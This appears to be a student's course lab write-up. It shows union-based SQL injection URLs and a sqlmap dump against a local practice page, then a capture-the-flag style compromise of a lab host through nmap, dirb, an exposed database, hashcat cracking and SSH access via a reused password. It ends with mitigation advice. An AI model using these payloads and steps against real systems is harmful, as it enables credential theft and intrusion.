# Class Activity 9.1 SQLi Review

**Deliverables**
1. ![{77CA36A4-4E45-4E96-A795-98EE8B1CDB77}](https://github.com/user-attachments/assets/ef9a50f8-10af-45d3-bc50-ec0a8f783bb7)
2. ![{64A1A41C-2B2D-4E28-9818-8EE2F07EB85F}](https://github.com/user-attachments/assets/b3e9d9b4-fa44-4097-bd35-5bb16bcb4ace)
3. ![{28963E04-41D3-47AD-9A2F-00B2A74BC886}](https://github.com/user-attachments/assets/affa556c-d31d-423c-9c08-0b972980e97d)
4. ```http://127.0.0.1:8090/Less-1?id=-1%27%20union%20all%20select%201,DATABASE(),CURRENT_USER;%20--+```
![{51078B65-EC8D-40F3-8214-407ED971206D}](https://github.com/user-attachments/assets/8163dc14-b34e-4fb3-bd76-df85721c2581)
5. ```http://127.0.0.1:8090/Less-1?id=-1%27%20union%20all%20select%201,2,GROUP_CONCAT(table_name)%20FROM%20information_schema.tables%20--+```
![{4BD34B9F-7025-4154-8E51-57F6C2D2140A}](https://github.com/user-attachments/assets/3a24b92e-ddcf-4d18-9e07-10ce9662124d)
6. ```http://127.0.0.1:8090/Less-1?id=-1%27%20union%20all%20select%201,2,GROUP_CONCAT(username)%20FROM%20users%20--+```
![{BA0E4791-1758-48DC-AF79-87A26473C432}](https://github.com/user-attachments/assets/0d19be8e-eded-404e-a9ff-5161fe690f1b)
```http://127.0.0.1:8090/Less-1?id=-1%27%20union%20all%20select%201,2,GROUP_CONCAT(password)%20FROM%20users%20--+```
![{44B33B3A-F1E2-4B88-8DDD-F66D9B406459}](https://github.com/user-attachments/assets/a5294296-f36d-478d-81df-37966ad2c25e)

**Deliverable 7**
```
# -D specifies database, --dump outputs to terminal, -T specifies the table.
sqlmap http://127.0.0.1:8090/Less-1?id=1 -D security --dump -T users
```
![{B91A1E83-AE13-4AB4-8C27-7C62BAA77A27}](https://github.com/user-attachments/assets/16239ce6-7075-4bbd-b14d-747b96ed352e)

**Notes**
```
# union allows you to add on to a table another query right, left, or all.
union

# Group concat allows you to combine the array of results in a string.
GROUP_CONCAT(table_name)

# +--
The + in the url is a space and the -- is sql synatx to ignore everything after the --.
```

# Lab 9.2 - Exploit Gloin
 - Target IP Address - 10.0.5.31

```sudo namp -sn 10.0.5.0/24 --dns-servers 10.0.5.22```

 - Open Ports - 22 ssh version 7.7, 443 tcp http apache httpd 2.4.51 openssl 1.1.1 php 7.3.31, ms-wbt-server Microsoft Terminal Services.

```nmap -sV 10.0.5.31```

 - web page directories 

```dirb https://10.0.5.31/entrance_exam```

![image](https://github.com/user-attachments/assets/642f571b-b341-45c1-a360-86c0fc2f9437)
 - Discovered Vulnerability

Initial Attempt
![image](https://github.com/user-attachments/assets/6283e84f-3d39-45ed-96d2-c967078ffcb7)

This would allow you to leverage cgi-bin to execute remote code. Allowing for me to setup a reverse shell to the target. However, cgi-bin was not on this sytem.

After trying exploit cve-2021-42013.sh for apache 2.4.51 I realized cgi-bin was not on this system. I looked at dirb again. I saw that there is a directory /entrance_exam/db. I navigated there and downloaded the exam_db.db file. In the data I found the hashed administrator credentials.

![image](https://github.com/user-attachments/assets/69c63fe0-b385-4b77-ae07-aa36c3145680). 

I decided to try to crack this using hash cack and the rockyou.txt dictionary.
 - How you achieved a foothold

I ran 

```
hashcat hash.txt /usr/share/wordlists/rockyou.txt on my personal kali system (it has more resources for faster cracking.)
```
 - How you achieved root/Administrative level compromise

With the decrypted administrator password I decided to see if the Administrator user might of been configured with the same password as the Administrator user in the database. Luckily for me, this worked and I was able to SSH right into the Administrator user giving me root permissions.

![image](https://github.com/user-attachments/assets/d6af166d-82ad-42f0-b323-288574de81dd)
 - User Flag

Navigating to the C:\Users directory I run an LS.

![image](https://github.com/user-attachments/assets/6b0ac764-7a04-415a-b5c2-5296a37f2140)

Then I cd into gloin and then ls to find the user-flag.txt

![image](https://github.com/user-attachments/assets/6d78a2bb-009a-447a-8072-8669ecbe0c6a)
 - Root Flag

![image](https://github.com/user-attachments/assets/e232261e-f854-4f99-940b-3bbb986ee90f)

 - How might the vulnerabilities be mitigated by the systems administrator and developer?
To mitigate the vulnerabilities the admin would first want to make the database that contains the administrator password hash for the database private and not accessible by the public users. Second, the system admin should not reuse passwords for the Administrator account on the system itself. You could also disable remote login via ssh to the administrator user as well for additional security.

# Deliverable 2 - Reflection
Finding an exploit that worked on the systems http version was difficult. The one I found was reliant on cgi-bin which dirb reported as not existing when it returned a 443 error. The exploit I found could of lead to remote code execution allowing me to connect via bash shell however, dirb also revealed there were many exposed directories and files from the /entrance_exam directory. This is where I was able to find the database username. Luckily the passwords were the same for the administrator accounts. If the passwords were not the same I would of had to get a reverse shell to the system as user apache then cat /etc/passwd and /etc/shadow to get the hash of the administrator account.



